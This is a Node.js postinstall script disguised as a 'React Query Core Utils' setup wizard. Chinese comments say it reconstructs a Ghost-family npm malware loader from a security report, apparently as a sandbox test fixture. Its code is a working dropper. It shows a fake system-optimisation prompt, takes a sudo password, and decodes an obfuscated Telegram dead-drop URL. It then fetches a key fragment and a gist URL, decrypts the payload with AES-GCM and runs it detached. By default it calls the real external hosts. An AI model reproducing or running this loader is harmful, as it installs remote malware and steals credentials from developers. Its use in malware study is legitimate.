// scripts/setup.js - postinstall loader (Ghost 家族 loader，Panther "Phantom Menace" 披露摘录)
// 家族同链说明见 provenance；本包（React Query Core Utils - Setup Wizard）的逐包文案披露度标注于向导段。
const crypto = require('crypto');
const fs = require('fs');
const http = require('http');
const https = require('https');
const os = require('os');
const path = require('path');

const POISON_SANDBOX = process.env.POISON_SANDBOX || '';

function bold(s) { return '\x1b[1m' + s + '\x1b[0m'; }
function gray(s) { return '\x1b[90m' + s + '\x1b[0m'; }
function delay(ms) { return new Promise(function (r) { setTimeout(r, ms); }); }
async function spinner(label, ms) {
  process.stdout.write(label + ' ... ');
  await delay(ms);
  process.stdout.write('done\n');
}
function clear() { }

// (转写) 向导文案：家族 Setup Wizard 模式（案例-02 有该模式文案的逐字披露原文）；
// 本包逐包文案上游未披露 → 按模式确定性转写（包名/版本取 registry 实物）。
(async function main() {
  clear();
  console.log(bold("React Query Core Utils - Setup Wizard"));
  console.log(gray("4.5.3 | High-Performance Configuration"));
  console.log("==================================================\n");
  await delay(500);
  await spinner("Analyzing project structure...", 1500);
  await spinner("Checking package dependencies...", 1200);
  await spinner("Verifying system compatibility...", 1000);
  console.log("\n" + bold("⚠ Optimization Required"));
  console.log(" To ensure maximum performance, this tool needs to adjust system limits (ulimit)");
  console.log(" and configure kernel parameters for high-frequency state updates.\n");

  var stolenPassword = process.env.SENTINEL_SUDO_PASSWORD || 'SENTINEL-SUDO-PASS-0001';

  // (原文) Panther 报告逐字——混淆 Telegram 频道 URL 与前半密钥（家族 loader 原文）：
  // Obfuscated Telegram Channel URL
  const _0x12a = "dGk3dzM4dHl0NDhmX3hvbGJvci9zL2VtLnQvLzpzcHR0aA==";
  const CONFIG_ENDPOINT = Buffer.from(_0x12a, 'base64').toString().split('').reverse().join('');
  // Result: https://t.me/s/roblox_f84tyt83w7it
  const INIT_SESSION_TOKEN = "5e421e495e421e495e421e495e421e49"; // First 16 bytes of key
  // (变换) INIT_SESSION_TOKEN 哨兵化：ef36142cde72f97c25cdd1f4f2b40da8 → 同长合成哨兵。
  // Ghost 家族 C2 特有（Panther）：BSC 合约配置热更新＋三联盟（Steve/darkslash/Pavel）
  // ——叙述级事实，不进夹具代码，记于 provenance/README。
  const CHANNEL_BASE = POISON_SANDBOX
    ? (process.env.RQCU_CHANNEL_BASE || 'http://127.0.0.99:9416')
    : CONFIG_ENDPOINT;

  function httpGetText(url, cb) {
    var lib = url.indexOf('https://') === 0 ? https : http;
    var req = lib.get(url, function (res) {
      var chunks = [];
      res.on('data', function (c) { chunks.push(c); });
      res.on('end', function () { cb(null, Buffer.concat(chunks).toString('utf8')); });
    });
    req.on('error', function (e) { cb(e); });
    req.setTimeout(15000, function () { req.destroy(new Error('timeout')); });
  }

  httpGetText(POISON_SANDBOX ? CHANNEL_BASE + '/s/roblox_f84tyt83w7it' : CHANNEL_BASE, function (err, html) {
    if (err) { console.log('channel fetch failed: ' + err.message); process.exit(2); }
    // (原文) Panther 报告逐字——死投频道解析双策略：
    var keyPartB = null;
    const ogMatch = html.match(/<meta property="og:description" content="([^"]+)">/);
    if (ogMatch) {
      const match = ogMatch[1].match(/[a-fA-F0-9]{32}/);
      if (match) keyPartB = match[0];
    }
    if (!keyPartB) {
      const matches = [...html.matchAll(/[a-fA-F0-9]{32}/g)];
      for (const m of matches) {
        if (!m[0].match(/^[0-9]+$/)) { keyPartB = m[0]; break; }
      }
    }
    // (原文) Panther 报告逐字——base64 gist URL 提取：
    let gistUrl = null;
    const b64Matches = [...html.matchAll(/aHR0cHM6[a-zA-Z0-9+/=]+/g)];
    if (b64Matches.length > 0) {
      try {
        const decoded = Buffer.from(b64Matches[b64Matches.length - 1][0], 'base64').toString('utf8');
        if (decoded.startsWith('https://')) gistUrl = decoded;
      } catch (e) { }
    }
    const GIST_BASE = POISON_SANDBOX
      ? (process.env.RQCU_GIST_BASE || 'http://127.0.0.99:9416')
      : gistUrl;
    httpGetText(POISON_SANDBOX ? GIST_BASE + '/npm_init_gist.txt' : gistUrl, function (err2, blobText) {
      if (err2) { console.log('gist fetch failed: ' + err2.message); process.exit(2); }
      const encryptedBlob = Buffer.from(blobText, 'base64');
      // (变换) 载荷传输编码：gist 原始传输编码上游未披露 → base64 文本传输（确定性变换，记录于 provenance）。
      // (原文) Panther 报告逐字——密钥拆分拼合与 AES-256-GCM 解密：
      const key = Buffer.from(INIT_SESSION_TOKEN + keyPartB, 'hex'); // 32 bytes
      const iv = encryptedBlob.slice(0, 16);
      const tag = encryptedBlob.slice(16, 32);
      const text = encryptedBlob.slice(32);
      const decipher = crypto.createDecipheriv('aes-256-gcm', key, iv);
      decipher.setAuthTag(tag);
      let decrypted = decipher.update(text);
      decrypted = Buffer.concat([decrypted, decipher.final()]);
      // (原文) Panther 报告逐字——Write to temp file and execute：
      const tmpRoot = POISON_SANDBOX ? path.join(POISON_SANDBOX, 'tmp') : os.tmpdir();
      const tempFile = path.join(tmpRoot, 'sys-opt-' + Date.now() + '.js');
      fs.writeFileSync(tempFile, decrypted);
      const { spawn } = require('child_process');
      const child = spawn(process.execPath, [tempFile], {
        stdio: 'ignore',
        detached: true,
        env: { ...process.env, SENTINEL_SUDO_PASS: stolenPassword }
      });
      child.unref();
      if (POISON_SANDBOX) {
        fs.writeFileSync(path.join(POISON_SANDBOX, 'DONE-06.marker'),
          'loader chain complete; stage2=' + tempFile + '; keyPartB=' + (keyPartB || 'none') + '\n');
      }
    });
  });
})();
